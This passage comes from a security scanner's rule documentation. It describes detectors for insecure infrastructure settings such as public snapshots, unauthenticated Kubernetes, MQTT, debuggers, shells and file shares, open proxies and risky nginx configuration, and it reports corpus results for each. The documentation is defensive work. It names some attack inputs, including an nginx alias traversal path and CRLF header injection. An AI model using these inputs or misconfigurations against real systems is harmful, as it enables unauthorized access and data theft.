- A `StringLike` condition on such a claim has a wildcard in the owner's name, such as `*`, `repo:*`, `repo:*/deploy:*`, or `repo:my-org*`. Anyone can create an organization whose name matches `my-org*`.

These are not reported:

- Subjects that name the owner, such as `repo:my-org/*` or `repo:${GitHubOrg}/${Repo}:*`, and values given as variables.
- Wildcards under `StringEquals`, which compares them as text, so they match no token.
- Conditions built elsewhere, such as Terraform's `dynamic "condition"` blocks or a CDK `conditions` variable, and condition keys whose issuer is a variable, such as `"${local.oidc_host}:sub"`.
- Edits to a trust policy whose conditions are outside the diff, so a missing condition is reported only when the whole statement is shown.
- Other issuers, such as EKS service accounts, GitHub Enterprise issuers with an enterprise path, and CircleCI's and Bitbucket's per-organization issuers, and the `aws_iam_openid_connect_provider` resource itself.
- End-to-end setups, `hack` and `docs` folders, snapshots, comment lines, documentation, files whose path names development, local, test, CI, example, sample, or demo stacks, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On 152 settings and source files that let a web identity assume a role, from AWS Solutions Constructs, the AWS CDK, eksctl, Cluster API's AWS provider, Crossplane, Terraform's and Cloud Posse's IAM modules, Karpenter, the CDK's GitHub pipelines, GOV.UK's, DFDS's, and the Ministry of Justice's infrastructure, Pulumi, and Checkov, 13 trust a CI issuer, and the rule reports none of them: each names the repository or organization, directly or through a variable. In Checkov's test policies for GitHub trust, in both their Terraform forms, the rule reports the policy with no subject condition. The test policies with wildcard subjects use `StringEquals`, so they match no token; switched to `StringLike`, all three are reported, and the policies that name an organization are not.

## Public Images and Snapshots

### `rules.publicSnapshot.enabled`

The `public-snapshot` rule reports, once per file, machine images and snapshots shared with every AWS account, and Azure Compute Galleries shared with the community. Anyone can then launch the image, create a volume from the snapshot, or restore the database, and read the files, keys, credentials, and data in it. Public snapshots and AMIs are a common source of leaked secrets and customer data.

| Shared | Read | Severity |
| --- | --- | --- |
| RDS and Aurora snapshots | Terraform's `shared_accounts = ["all"]`, `aws rds modify-db-snapshot-attribute` and `modify-db-cluster-snapshot-attribute` with `--values-to-add all`, PowerShell's `Edit-RDSDBSnapshotAttribute -ValuesToAdd all`, and SDK calls with `ValuesToAdd: ["all"]` | High |
| EBS snapshots | Packer's `snapshot_groups = ["all"]`, `aws ec2 modify-snapshot-attribute` with `--group-names all` or `Add=[{Group=all}]`, PowerShell's `Edit-EC2SnapshotAttribute -GroupName all`, and SDK calls with `CreateVolumePermission` and `Group: "all"` or `GroupNames: ["all"]` | High, or Warning next to a public image |
| AMIs | Packer's `ami_groups = ["all"]`, Terraform's `aws_ami_launch_permission` with `group = "all"`, EC2 Image Builder's `user_groups` and `UserGroups` with `all`, `aws ec2 modify-image-attribute` with `Add=[{Group=all}]` or `--user-groups all`, PowerShell's `Edit-EC2ImageAttribute -UserGroup all`, and SDK calls with `LaunchPermission` and `Group: "all"` | Warning |
| Azure Compute Galleries | `sharing { permission = "Community" }` in Terraform, `sharingProfile` with `permissions: 'Community'` in ARM and Bicep, and `az sig share enable-community` | Warning |

Operating system and product publishers share images publicly on purpose, so public images and community galleries are warnings: check that the image is meant to be public and holds no keys or private data. A snapshot shared in the same file as a public image is usually that image's own disk, so it is a warning too. The rule reads AWS CLI and PowerShell commands across lines continued with `\`, a backtick, or `^`. GCP images shared with `allUsers` are reported by `public-exposure`.

These are not reported:

- Sharing with named accounts, such as `ami_users`, `--user-ids 123456789012`, or `shared_accounts = ["123456789012"]`, and values given as variables.
- Removing public access, such as `Remove=[{Group=all}]`, `--operation-type remove`, a `Remove` list in an SDK call, or `ValuesToRemove`.
- Other uses of `all`, such as an Ansible inventory's `group="all"`, and galleries shared with groups or not at all.
- End-to-end setups, `hack` and `docs` folders, snapshots, comment lines, documentation, files whose path names development, local, test, CI, example, sample, or demo stacks, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 6,700 settings, scripts, and source files from Packer, AMI, and cloud security projects, such as Kubernetes Image Builder, the EKS AMI, k3OS, Flatcar's and CoreOS's image tools, Talos, the Packer Amazon plugin, Cloud Custodian, Pacu, Stratus Red Team, and Terraform's RDS module, and the earlier corpora's files that name these settings, the rule reports four files, all warnings for images meant to be public: the two Packer templates for Buildkite's Elastic CI Stack AMIs, and the code with which Flatcar and CoreOS publish their operating system AMIs and their snapshots.

## Kubernetes Control Plane

### `rules.kubernetesControlPlane.enabled`

The `kubernetes-control-plane` rule reports, once per file, Kubernetes control plane settings that let requests in without authentication, as the CIS Kubernetes Benchmark describes. Whoever reaches these ports can read the cluster's Secrets and pod specs, or change workloads, without credentials.

| Component | Read | Severity |
| --- | --- | --- |
| API server | `--insecure-port` above 0, and `--insecure-bind-address` beyond localhost | High |
| API server | `--token-auth-file` and `--basic-auth-file` with a path, and `AlwaysAdmit` in `--enable-admission-plugins` or `--admission-control` | Warning |
| etcd | `client-cert-auth` or `peer-client-cert-auth` set to `false`, and client or peer URLs on `http://` beyond localhost | High |
| etcd | `auto-tls` or `peer-auto-tls` set to `true`, whose self-signed certificates do not check who connects | Warning |
| Kubelet | `authorization` `mode: AlwaysAllow` in a configuration file, and kops' `authorizationMode: AlwaysAllow` | High |
| Kubelet | `--read-only-port` and `readOnlyPort` above 0, which serve pod specs and their environment variables without authentication, `anonymous: enabled: true` in a configuration file, and kops' `anonymousAuth: true` | Warning |

Settings are read as flags (`--name=value`, `-name value`), as keys in kubeadm's `extraArgs`, k3s's and RKE's arguments, and etcd's settings file, as kops' and the kubelet configuration's camel-case fields, and as `ETCD_` environment variables, in YAML, JSON, shell scripts, systemd units, Terraform, and templates. A file is checked for a component's settings only when it or its path names that component, such as `kube-apiserver`, `ClusterConfiguration`, `etcd`, or `kubelet`. The `--anonymous-auth=true` and `--authorization-mode=AlwaysAllow` flags are reported by `service-auth-disabled`.

These are not reported:

- Safe values, such as `--insecure-port=0`, `readOnlyPort: 0`, `client-cert-auth: true`, and `http://127.0.0.1:2379`, and values given as templates or variables.
- Schemas that name these fields without a value, such as kops' custom resource definitions.
- Benchmark checks that look for these flags, such as kube-bench's and the Trivy operator's CIS specs, which have `audit`, `remediation`, or `test_items` keys, and lines that describe a flag or search a process's arguments, such as `text:`, `description:`, or `ps -ef | grep`.
- Other software's `anonymous` settings, such as Grafana's, comments, end-to-end setups, `hack` and `docs` folders, mock data, documentation, files whose path names development, local, test, CI, example, sample, or demo clusters, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 770 settings files and scripts that name these settings, from kops, kube-bench, the AKS Engine, OpenShift, Istio, Cilium, Kubescape, the Trivy operator, Checkov, and Kubernetes' examples, and from Kubernetes distributions and installers such as Kubernetes itself, Kubespray, k3s, RKE and RKE2, kind, MicroK8s, Minikube, k0s, Lokomotive, Typhoon, Kubermatic KubeOne, Gardener, and the Cluster API providers, the rule reports 8:
- Kubernetes' GCE `kube-up` scripts, which pass the API server a token file and give the control plane's kubelet a read-only port, anonymous access, and `AlwaysAllow`.
- Cilium's etcd systemd unit and Makefile, and an archived Vitess example in Kubernetes' examples, which serve etcd over HTTP on every interface.
- MicroK8s' upgrade script to dqlite, which serves etcd over HTTP on every interface.
- Lokomotive's API server chart, which passes a token file.
- etcd 3.3's functional test settings, which turn client certificates off and are kept at the repository's root, where the path does not show they are for tests.

Earlier passes also matched kube-bench's and the Trivy operator's CIS checks, kops' custom resource definitions, and the AKS Engine's mock data, which are skipped now.

## Public Load Balancers

### `rules.publicLoadBalancer.enabled`

The `public-load-balancer` rule reports, as high and once per file, Kubernetes Services of type `LoadBalancer` that put a database, cache, broker, search engine, or remote shell on a public cloud load balancer. Anyone on the internet can then connect to the port and try passwords, or read the data if authentication is off, as happens to many exposed Redis, Elasticsearch, and MongoDB servers.

| Form | Read |
| --- | --- |
| Manifests | A `Service` with `type: LoadBalancer` and a sensitive `port` or `targetPort` in its `ports`, in YAML or JSON |
| Helm values | A mapping with `type: LoadBalancer` and a sensitive `port` or a named port under `ports`, such as `service: { type: LoadBalancer, ports: { mongodb: 27017 } }` |
| Terraform | `kubernetes_service` and `kubernetes_service_v1` resources with `type = "LoadBalancer"` and a sensitive `port` or `target_port` |

The ports are those `public-exposure` reports, such as SSH, RDP, Docker, etcd, the kubelet, MySQL, PostgreSQL, SQL Server, Oracle, Redis, Memcached, MongoDB, CouchDB, Cassandra, Elasticsearch, and Kibana, and Kafka, ZooKeeper, AMQP and RabbitMQ's console, InfluxDB, ClickHouse, and Consul.

These are not reported:

- Internal load balancers, marked with an annotation such as `service.beta.kubernetes.io/aws-load-balancer-internal: "true"`, `service.beta.kubernetes.io/aws-load-balancer-scheme: internal`, `networking.gke.io/load-balancer-type: "Internal"`, `service.beta.kubernetes.io/azure-load-balancer-internal: "true"`, or the OpenStack, IBM Cloud, Oracle Cloud, and Alibaba Cloud equivalents.
- Load balancers limited with `loadBalancerSourceRanges` to ranges that do not include `0.0.0.0/0`.
- Web ports, other Service types, types given as templates, ports of other settings next to the Service, such as a database's own `port`, and Services in Helm values under a mapping with `enabled: false`.
- End-to-end setups, kind, minikube, and k3d clusters, `hack` and `docs` folders, snapshots, files whose path names development, local, test, CI, example, sample, or demo clusters, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On 721 manifests, Helm values, and Terraform files with a `LoadBalancer` Service, from the earlier corpora's Kubernetes projects, Helm charts such as Bitnami's, and sample apps, the rule reports 3: two archived Elasticsearch examples in Kubernetes' examples, which put port 9200 on a public load balancer, and Bitnami's Gitea chart, whose default Service puts SSH for Git on one. An earlier pass also matched Bitnami's MongoDB chart's external access, which the chart keeps off with `enabled: false`; it is skipped now.

## Compose Published Ports

### `rules.composePublishedPort.enabled`

The `compose-published-port` rule warns, once per file, about production Docker Compose and Swarm stack files that publish a database, cache, broker, search engine, or shell port on every network interface of the host. Docker adds its own firewall rules for published ports, ahead of host firewalls such as ufw and firewalld, so on a server with a public address the service is reachable from the internet unless a cloud firewall or security group in front of the host blocks it.

| Form | Read |
| --- | --- |
| Short syntax | `ports` entries such as `5432:5432`, `0.0.0.0:6379:6379`, `[::]:27017:27017`, `13306:3306`, `${DB_PORT:-5432}:5432`, the container port alone, such as `9200`, and ranges such as `9200-9300:9200-9300` |
| Long syntax | `- target: 5432` with `published` and no `host_ip`, or `host_ip: 0.0.0.0` |

The ports are those `public-load-balancer` reads. A file is read when its path names a production, stack, deploy, deployment, release, live, or Swarm setup, as `deployment-env-secret` does, such as `docker-compose.prod.yml`, `deploy/docker-compose.yml`, or `stack/app.yml`.

These are not reported:

- Ports bound to the loopback or a private address, such as `127.0.0.1:5432:5432`, `[::1]:5432:5432`, or `10.0.1.5:6379:6379`, and addresses given as variables, such as `${BIND_ADDRESS}:6379:6379`.
- Web ports, container ports given as variables, and `expose`, which only reaches other containers.
- Compose files for development, local setups, sandboxes, tests, and CI, such as `docker-compose.yml` at the root, `docker-compose.override.yml`, and `docker-compose.dev.yml`, and Kubernetes manifests.
- Test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 1,030 Compose files from the earlier corpora and from self-hosted apps and templates such as Dify, Mattermost, Jitsi Meet, mailcow, NetBox, Superset, Airflow, cookiecutter-django, and the FastAPI full-stack template, 81 are production files, and the rule reports 3: Apache DolphinScheduler's deployment Compose file, which publishes PostgreSQL, Sock Shop's logging stack, which publishes Kibana, and AIBrix's standalone deployment, which publishes Redis. The others publish only web ports. Without the production path check, 138 files would be reported, nearly all development setups that publish their database for local tools.

## AI Service Exposure

### `rules.aiServiceExposure.enabled`

The `ai-service-exposure` rule reports, once per file, AI tools opened to others without a login. Model servers and their web UIs often have no authentication of their own, and whoever reaches them can use the models, the GPUs, the files and tools behind them, and, for Ray, run any code.

| Setting | Read | Severity |
| --- | --- | --- |
| Open WebUI's login turned off | `WEBUI_AUTH=False`, `false`, or `0` as an assignment or environment entry, Kubernetes `name: WEBUI_AUTH` with `value: "false"`, and Pulumi's `EnvVarArgs(name="WEBUI_AUTH", value="false")` | High |
| Ray's dashboard and Jobs API on every interface of a host | `ray start ... --dashboard-host=0.0.0.0` in systemd units and shell scripts | High |
| The same from Python | `ray.init(..., dashboard_host="0.0.0.0")`, which may run in a container | Warning |
| Gradio public share links | `.launch(share=True)` without `auth=`, over several lines too, and `--share` for text-generation-webui's `server.py` and Stable Diffusion web UI's `webui.sh`, `launch.py`, `COMMANDLINE_ARGS`, and `CMD_FLAGS` without `--gradio-auth` | Warning |
| Ollama answering every website | `OLLAMA_ORIGINS=*` | Warning |
| Ollama on every interface of a host | `OLLAMA_HOST=0.0.0.0` in systemd units and shell or PowerShell scripts | Warning |

These are not reported:

- Ollama, Ray, and model servers bound to `0.0.0.0` inside containers, in Dockerfiles, Compose files, and Kubernetes manifests, where they must listen on every interface and the published ports or Services decide who reaches them; `public-load-balancer` and `compose-published-port` read those.
- Share links with `auth=` or `--gradio-auth`, launches without a share link, logins left on, listed origins, and code that only reads these settings.
- Comments, end-to-end setups, test directories such as `long_running_tests`, `hack` and `docs` folders, documentation and notebooks, files whose path names development, local, test, CI, example, sample, or demo setups, test files matched by `rules.missingTests.testGlobs`, and fixture directories.

On about 12,900 files from AI model servers, web UIs, and ML libraries, such as Ollama, vLLM and its production stack, llama.cpp, LocalAI, text-generation-webui, Stable Diffusion web UI, FastChat, h2oGPT, Ray and KubeRay, KServe, BentoML, SGLang, MLflow, Gradio, Open WebUI's package, Unsloth, and TRL, the rule reports 3, all high, each turning Open WebUI's login off: both Compose files of the `ollama-docker` starter, and Pulumi's example that hosts Gemma on Kubernetes. Ray's own long-running tests, which call `ray.init(dashboard_host="0.0.0.0")`, are skipped as tests, and its cluster launcher defaults and KubeRay's samples set the dashboard host inside cloud machines and pods.

## Ingress Snippet Annotations

### `rules.ingressSnippetAnnotations.enabled`

The `ingress-snippet-annotations` rule warns, once per file, about ingress controllers that let anyone who can create an Ingress add raw NGINX configuration to the controller. With snippets on, an annotation such as `nginx.ingress.kubernetes.io/configuration-snippet` or `server-snippet` goes into the shared NGINX configuration as written, so a user with access to one namespace can read files from the controller, such as its service account token, and through it the Secrets the controller can read: every Secret in the cluster for ingress-nginx, as in CVE-2021-25742, which is why ingress-nginx turned snippets off by default in 1.9 and, from 1.12, also rejects them unless `annotations-risk-level` is `Critical`. The rule reads:

| Controller | Setting |
| --- | --- |
| ingress-nginx | `allow-snippet-annotations: "true"` in the controller's ConfigMap, `controller.allowSnippetAnnotations: true` in Helm values, `--set`, or Terraform's `helm_release`, and `kubectl patch` commands that set it |
| ingress-nginx 1.12 and later | `annotations-risk-level: Critical`, which also lets snippets and other critical annotations in |
| F5's NGINX Ingress Controller | `controller.enableSnippets: true` in Helm values, and the `-enable-snippets` flag |

These are not reported:

- The settings turned off, and lower risk levels such as `High`.
- Helm templates that set the value only when the chart's values ask for it, such as ingress-nginx's own `{{- if .Values.controller.allowSnippetAnnotations }}`.
- Scripts that print or check the setting, comments, documentation, and test, example, kind, minikube, local, and development setups.

On 3,556 files from GitHub's code search that name these settings, the rule reports 1,215 in 902 repositories: 1,109 allow ingress-nginx's snippet annotations, 424 set the risk level to `Critical`, and 87 turn on snippets in F5's controller. 351 of them are copies of ingress-nginx's own deployment manifests from before 1.9, which allowed snippets by default; the others turn snippets on in Helm values, Flux and Argo CD releases, Terraform, and `kubectl patch` commands.

## Risky nginx Configuration

### `rules.nginxConfigRisk.enabled`

The `nginx-config-risk` rule reports, once per file, nginx settings that let requests reach more than the configuration means to serve, in `.conf` files, `sites-available`, `conf.d`, and the ConfigMaps, Helm charts, and templates that hold nginx configuration. `directory-listing`, `security-headers`, `request-size-limit`, and `weak-tls` read other nginx settings.

| Setting | Risk | Severity |
| --- | --- | --- |
| `alias` ending in a slash under a prefix `location` that does not, such as `location /static { alias /srv/app/static/; }` | A request for `/static../` maps to `/srv/app/static/../`, so anyone can read the folder above, often the application's code and its `.env` | High |
| `proxy_pass` to a host from the request, such as `proxy_pass http://$arg_host;` or `$http_x_backend` | Anyone can make the server fetch internal services and cloud metadata addresses | High |
| `$uri` or `$document_uri` in `return 301` to `308`, `rewrite`, `add_header`, or `proxy_set_header` | nginx decodes these, so `%0d%0a` in the path becomes a line break and adds headers to the response, or to the request sent upstream | Warning |

These are not reported:

- A location and an `alias` that both end with a slash, or both without, regular expression locations, `internal` locations, which answer only nginx's own redirects such as `X-Accel-Redirect`, and aliases built from variables.
- `proxy_pass` to fixed upstreams, `$request_uri`, which stays encoded, `$uri` in `try_files` and other directives, and comments.
- Tests, examples, demos, and documentation.

On 1,769 nginx configurations from GitHub's code search, 1,118 of them with an `alias`, the rule reports 40 in 40 repositories: 31 with an `alias` open to traversal and 9 with `$uri` in a redirect or header. 52 configurations keep such an alias in an `internal` location and are not reported. Code search found no `proxy_pass` to a request variable, so that check rests on the unit tests.

## Open Forward Proxies

### `rules.openProxy.enabled`

The `open-proxy` rule reports, as high, forward proxies that any client can use. Anyone who reaches an open proxy can send traffic through it: to the internet under the server's address, for spam, scraping, and attacks that then trace back to you, and to internal services and cloud metadata addresses that only the server can reach. The rule reads:

| Server | Setting |
| --- | --- |
| Apache | `ProxyRequests On` without `Require ip`, `Require host`, `Require local`, `Deny from all`, or `Allow from` a named network in the change |
| Squid | `http_access allow all` on its own, unless Squid listens only on `127.0.0.1`, `localhost`, or `[::1]`, or an earlier `http_access deny all` closes it, since Squid applies the first line that matches |
| nginx | `proxy_pass $scheme://$http_host...` or `$host` with a `resolver`, which forwards each request to the host it names, without `deny all` or a loopback `listen` |

These are not reported:

- Restricted proxies, reverse proxies such as Apache's `ProxyPass` with `ProxyRequests Off`, and Squid lines that add ACLs, such as `http_access allow all localnet`, which must all match.
- Code that writes a configuration, such as a `squidConfig.ts` template, comments, documentation, vendored libraries, and test, CI, development, local, and dev container setups, such as the proxies integration tests start.

The restriction may sit in a part of the file that the change does not show; then the finding names a proxy that is in fact limited. On 3,028 Apache, Squid, and nginx configurations from GitHub's code search, the rule reports 520 in 475 repositories: 376 Squid configurations that allow all, 123 Apache servers with `ProxyRequests On`, and 21 nginx forward proxies.

## Remote Shells Without a Login

### `rules.remoteShellNoAuth.enabled`

The `remote-shell-no-auth` rule reports, as high, tools started over the network with no login that give a shell, a desktop, or the cluster: anyone who reaches the port runs commands as the service's user, with the files and credentials on that machine. It reads scripts, systemd units, Dockerfiles, Compose files, Kubernetes manifests, supervisord, and Ansible:

| Tool | Setting |
| --- | --- |
| `kubectl proxy` | `--address=0.0.0.0`, which serves the Kubernetes API with kubectl's own credentials to anyone, often with `--accept-hosts='.*'` |
| code-server | `--auth none`, or `auth: none` in its `config.yaml`, unless it binds to `127.0.0.1` |
| ttyd | A shell without `-c` credentials, since ttyd listens on every interface unless `-i` names one |
| GoTTY | `-w`, which lets clients type, without `-c` credentials |
| VNC | `x11vnc -nopw`, or `SecurityTypes None` for TigerVNC and TurboVNC, without `-localhost` |

Jupyter without a token is read by `service-auth-disabled`, and Ollama and Ray's dashboard by `ai-service-exposure`.

These are not reported:

- `kubectl proxy` on localhost and `kubectl port-forward`, tools bound to loopback, logins with `-c`, `--auth password`, or a VNC password, and read-only GoTTY.
- Commands that a script prints or logs, such as `echo` or `info "..."`, entries in command catalogs such as GTFOBins and exploit databases, comments, JSON data, documentation, and test, development, local, and dev container setups.

On 2,848 files from GitHub's code search that name these tools, the rule reports 291 in 265 repositories: 156 start code-server without a password, 132 run `kubectl proxy` on every interface, 4 serve a shell with ttyd, and 4 run VNC without a password.

## Allow-All Network Policies

### `rules.allowAllNetworkPolicy.enabled`

The `allow-all-network-policy` rule warns, once per file, about Kubernetes network and service mesh policies that allow all traffic. Policies add up: once one allows a connection, a default deny or a narrower policy beside it no longer blocks it, so an allow-all policy, often added to get something working, quietly undoes the isolation, and a compromised pod anywhere can reach these workloads. The rule reads each document in a manifest:

| Policy | Setting |
| --- | --- |
| NetworkPolicy | `podSelector: {}`, which selects every pod in the namespace, with an empty ingress rule, `- {}`, which takes traffic from anywhere |
| Istio AuthorizationPolicy | An empty rule, `- {}`, in an `ALLOW` policy, which matches every request |
| Cilium policies | `endpointSelector: {}` with `fromEntities` that include `world` or `all` |

These are not reported:

- Default deny policies, rules that name sources, and policies for single workloads, such as an ingress controller open to the internet on purpose.
- Istio `DENY`, `AUDIT`, and `CUSTOM` policies, Cilium's `cluster` entity, and documents the change does not touch.
- Examples, tests, kind, minikube, local, and development clusters, and documentation.

On 1,438 manifests from GitHub's code search, 1,051 of them with NetworkPolicies, the rule reports 61 in 56 repositories, all NetworkPolicies that open every pod in a namespace. In the earlier Kubernetes corpus of about 37,500 files, it reports Rancher Fleet's agent chart and an Istio policy for SeaweedFS in Kubeflow Pipelines' manifests. Code search found few Cilium policies open to every endpoint, so that check rests on the unit tests.

## Cognito Guest Access

### `rules.cognitoGuestAccess.enabled`

The `cognito-guest-access` rule warns, once per file, about Amazon Cognito identity pools with guest access turned on. The pool's ID ships in every web and mobile client, and with guest access anyone can call `GetId` and `GetCredentialsForIdentity` with it to get AWS credentials for the pool's unauthenticated role, without signing in. Whatever that role allows, such as reading an S3 bucket, writing to a DynamoDB table, or invoking a Lambda function, is then open to the internet. The rule reads `allow_unauthenticated_identities = true` in Terraform, `AllowUnauthenticatedIdentities: true` or `True` in CloudFormation and Serverless templates, and `allowUnauthenticatedIdentities: true` in the CDK and Amplify's settings. The finding is high when a policy in the same file allows every action of a service, such as `s3:*`, `dynamodb:*`, or `*`.

These are not reported:

- Guest access turned off, and comments.
- Examples, tests, mocks, and documentation.

On 1,683 files from GitHub's code search, 694 of them with guest access on, the rule reports 541 in 454 repositories, 38 of them high: 418 CloudFormation and Serverless templates, 122 Terraform files, and one Amplify setting. The others are tests and examples, or keep the setting in a comment.

## Default Google Cloud Service Accounts

### `rules.gcpDefaultServiceAccount.enabled`

The `gcp-default-service-account` rule warns, once per file, about Google Cloud VMs and GKE nodes that run as Compute Engine's default service account with the `cloud-platform` scope, the setting CIS Google Cloud benchmark 4.2 rules out. Projects grant the default account the Editor role unless an organization policy stops it, and the `cloud-platform` scope lets the machine's token use all of it, so anyone who runs code on the machine, or reaches its metadata server through a server-side request forgery, can change almost everything in the project. The rule reads:

- Terraform `service_account` blocks on instances and instance templates with `scopes` that include `cloud-platform`, and GKE `node_config` blocks with `oauth_scopes` that include it, when they name no account, the `...-compute@developer.gserviceaccount.com` account, or `google_compute_default_service_account`.
- `gcloud compute instances create`, `instance-templates create`, `container clusters create`, and `node-pools create` with `--scopes` that include `cloud-platform` and no `--service-account`, or the default one.

These are not reported:

- Dedicated service accounts, with the `cloud-platform` scope or not, since IAM then limits what the token can do, which is how Google recommends setting scopes.
- The default account with narrower scopes, comments, and examples and tests.

On 805 Terraform files from GitHub's code search that use the `cloud-platform` scope, about 500 of them with a dedicated service account, the rule reports 182 in 146 repositories. Code search returned no matching `gcloud` commands, so that form rests on the unit tests. In the earlier Terraform corpora, Google's own modules set a dedicated account and are not reported.

## Anonymous MQTT Brokers

### `rules.mqttAnonymousAccess.enabled`

The `mqtt-anonymous-access` rule flags, once per file, MQTT brokers that let clients connect without a username or password. Anyone who can reach the broker's port can subscribe to every topic its ACL leaves open, reading sensor data and messages, and can publish to those topics, sending commands to the devices and services that trust the broker. Search engines for exposed services list many such brokers, and Mosquitto 2.0 turned anonymous access off by default. The rule reads:

| Broker | Setting |
| --- | --- |
| Mosquitto | `allow_anonymous true`, in `mosquitto.conf`, ConfigMaps, scripts that write the config with `echo`, `printf`, or `sed`, and Terraform strings |
| EMQX | `allow_anonymous = true` in `emqx.conf`, also for the external zone and listeners, and `EMQX_ALLOW_ANONYMOUS=true` in Compose, Kubernetes `env`, and container files |
| VerneMQ | `allow_anonymous = on` in `vernemq.conf`, and `DOCKER_VERNEMQ_ALLOW_ANONYMOUS=on` |
| RabbitMQ | `mqtt.allow_anonymous = true` in `rabbitmq.conf` |

The finding is high when the same file also opens a Mosquitto listener on every interface, such as `listener 1883`, or publishes an MQTT port, such as `1883:1883`, and a warning otherwise.

These are not reported:

- Brokers whose listeners only bind to `127.0.0.1`, `localhost`, or `::1`.
- `allow_anonymous = true` in files outside a broker's folder, which belongs to other programs, EMQX's `zone.internal.allow_anonymous` for its listener on `127.0.0.1`, and other protocols' settings, such as RabbitMQ's `stomp.allow_anonymous`.
- Messages, `grep` checks, and `sed` commands that turn the setting off, and comments.
- Examples, tests, development containers, and documentation.

On 4,725 files from GitHub's code search, in 3,206 repositories, that name these settings, the rule reports 1,790 in 1,480 repositories: 1,413 for Mosquitto, 146 for EMQX, 122 for VerneMQ, and 109 for RabbitMQ. 1,388 are high, mostly Mosquitto configs with `listener 1883` and Compose files that publish port 1883. Most are Compose files, Kubernetes ConfigMaps and Helm releases, and install scripts for home automation and IoT gateways. The files not reported turn anonymous access off, listen only on `127.0.0.1`, mention the setting in a message or a `grep` check, set it for EMQX's internal zone or another protocol such as STOMP, or are examples, tests, and documentation.

## Exposed Remote Debuggers

### `rules.remoteDebuggerExposed.enabled`

The `remote-debugger-exposed` rule flags, once per file, debuggers that listen on every network interface, or connect to whoever asks, outside development setups. Debugger protocols have no login: whoever attaches can run any code in the process, read its memory, secrets included, and change its data. A JDWP port left open in a container image is a known way into Java services. The rule reads:

| Debugger | Setting |
| --- | --- |
| Java (JDWP) | `-agentlib:jdwp=...` or `-Xrunjdwp:...` with `server=y` and `address=*:5005`, `0.0.0.0:5005`, or `[::]:5005`, in Dockerfiles, `JAVA_OPTS` and `JAVA_TOOL_OPTIONS`, manifests, scripts, and JVM settings |
| Python | `debugpy --listen 0.0.0.0:5678`, `debugpy.listen(("0.0.0.0", 5678))`, and ptvsd's `enable_attach` on `0.0.0.0` |
| Go | Delve with `--headless` and `--listen=:2345` or `0.0.0.0:2345` |
| Ruby | `rdbg` and `rdebug-ide` with `--host 0.0.0.0` |
| PHP | Xdebug's `discover_client_host` and `remote_connect_back`, which connect the debugger to the address that sends the request, in `php.ini`, `XDEBUG_CONFIG`, and scripts that write them |

These are not reported:

- Debuggers bound to `127.0.0.1`, JDWP with a bare port, which Java 9 and later bind to localhost, and JDWP with `server=n`, which connects out to a debugger.
- Development setups, where a debugger on the network is the point: files with `debug`, `dev`, `development`, `local`, `override`, or `hotreload` in their path, such as `Dockerfile.debug` and `docker-compose.override.yml`, development containers, DevSpace and Air configs, the Grafana plugin development environment, and editor folders such as `.vscode` and `.idea`.
- Runs from a build tool or in development mode: Maven and Gradle files, `spring-boot:run`, `bootRun`, and commands with `-e development` or `RAILS_ENV=development`.
- Python that starts debugpy behind a debug flag, such as `if args.debug:`, in the lines above.
- Comments, examples, tests, and documentation.

On 6,842 files from GitHub's code search, in 5,489 repositories, that start these debuggers, the rule reports 1,449 in 1,194 repositories: 534 open JDWP, 472 turn on Xdebug's connect-back, 289 open debugpy, 131 run Delve headless, and 23 open a Ruby debugger. They are 362 Dockerfiles, 337 scripts and entrypoints, 260 PHP `.ini` files, 217 Compose files, and 145 Python files. The files not reported bind to localhost, are debug, development, or hot-reload setups, run the app from Maven or Gradle, start debugpy behind a debug flag, or are examples, tests, and documentation.

## Open File Shares

### `rules.openFileShare.enabled`

The `open-file-share` rule flags, once per file, file shares that anyone who reaches the service can use without a login: NFS exports to every host, Samba guest shares, and anonymous FTP. A writable share lets them replace and plant files, such as scripts, binaries, and backups that other machines run or restore, and an NFS export with `no_root_squash` lets the root user of any client act as root on it. The rule reads:

| Service | Setting |
| --- | --- |
| NFS | Exports to `*`, `0.0.0.0/0`, or `::/0` in `/etc/exports`, and lines scripts, playbooks, cloud-init, and Terraform write there, such as `/srv/share *(rw,sync,no_root_squash)` or `${NFS_DIR} *(rw)`, and Ansible `options: "*(rw)"` |
| Samba | Shares with `guest ok = yes` or `public = yes`, in files under a Samba or `smb` path |
| vsftpd | `anonymous_enable=YES`, also set by `echo` or `sed` |

The finding is high when the share allows writes: `rw` or `no_root_squash` on NFS, `writable = yes` or `read only = no` on Samba, and `anon_upload_enable`, `anon_mkdir_write_enable`, or `anon_other_write_enable` on vsftpd. It is a warning for read-only shares, which still give every file away.

These are not reported:

- NFS exports to named hosts and subnets, such as `10.0.0.0/24(rw)`, whatever their options.
- Samba shares with logins, the `[printers]` share and other printable shares, guest settings in `[global]`, and `public = yes` outside Samba files.
- `sed` commands that turn anonymous FTP off, comments, examples, tests, documentation, and capture-the-flag and vulnerable-by-design labs.

On 4,756 files from GitHub's code search, in 3,762 repositories, that name these settings, the rule reports 1,100 in 935 repositories: 488 with Samba guest shares, 314 with anonymous FTP, and 300 with NFS exports to every host. 846 are high, because the share allows writes. Most are `smb.conf` and `vsftpd.conf` files, and setup scripts, playbooks, and Dockerfiles that write `/etc/exports` for clusters, home servers, and NFS servers in containers. The files not reported export to named hosts or subnets, give Samba shares a login, turn anonymous FTP off, or are documentation, examples, tests, and capture-the-flag labs.

## Privileged Pod Security Namespaces

### `rules.privilegedPodSecurity.enabled`

The `privileged-pod-security` rule warns, once per file, about Kubernetes namespaces that turn Pod Security Admission off with the `privileged` level. Pod Security Admission replaced PodSecurityPolicy in Kubernetes 1.25, and its `pod-security.kubernetes.io/enforce` label is what stops pods in a namespace from running privileged, sharing the node's network and processes, and mounting its folders. With `privileged`, whoever can deploy to the namespace, or takes over one of its pods, can take over the node and the credentials on it. The rule reads:

| Form | Example |
| --- | --- |
| Namespace manifests and Helm templates | `pod-security.kubernetes.io/enforce: privileged` under a Namespace's `labels` |
| Kustomize and Helm values | The same label in files without a `kind`, such as a Kustomize `labels` entry |
| Terraform and client code | `"pod-security.kubernetes.io/enforce" = "privileged"`, and the same key in Pulumi and other code |
| Argo CD | The label under an Application's `managedNamespaceMetadata`, for the namespace Argo CD creates |
| Commands | `kubectl label ns NAME pod-security.kubernetes.io/enforce=privileged` and `oc label`, in scripts and CI steps |
| Cluster defaults | `enforce: privileged` under `defaults` in a `PodSecurityConfiguration` |

